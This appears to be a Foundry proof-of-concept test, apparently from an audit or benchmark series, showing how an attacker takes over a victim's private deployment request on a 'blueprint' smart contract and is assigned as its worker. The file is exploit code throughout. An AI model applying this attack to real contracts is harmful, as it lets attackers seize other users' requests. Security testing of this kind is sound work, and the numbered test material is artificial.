// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_149_L04_r1 is ExhibitHarness {
    address constant VICTIM = address(0xBEEF);
    address constant WORKER = address(0xCAFE);
    address constant ATTACKER = address(0xA77A);

    function exploit() internal override {
        _impact("token_decimals", 18);

        _registerWorker();

        bytes32 pid = keccak256("private-deployment-project");
        string memory proposal = "proposal";
        string memory url = "https://example.com";

        vm.prank(VICTIM);
        bytes32 reqId = blueprint.createProjectIDAndPrivateDeploymentRequest(pid, proposal, WORKER, url);

        bytes memory data = abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid, reqId);

        vm.startPrank(ATTACKER);
        bool ok = _bypass("attackerClaimsPrivateDeployment", address(blueprint), data);
        vm.stopPrank();

        assertTrue(ok, "attacker could not claim private deployment request");

        (, address deployWorker) = blueprint.requestDeploymentStatus(reqId);
        assertEq(deployWorker, ATTACKER, "attacker was not assigned as worker");
    }

    function _registerWorker() private {
        vm.prank(WORKER);
        blueprint.setWorkerPublicKey(hex"1234");
    }
}
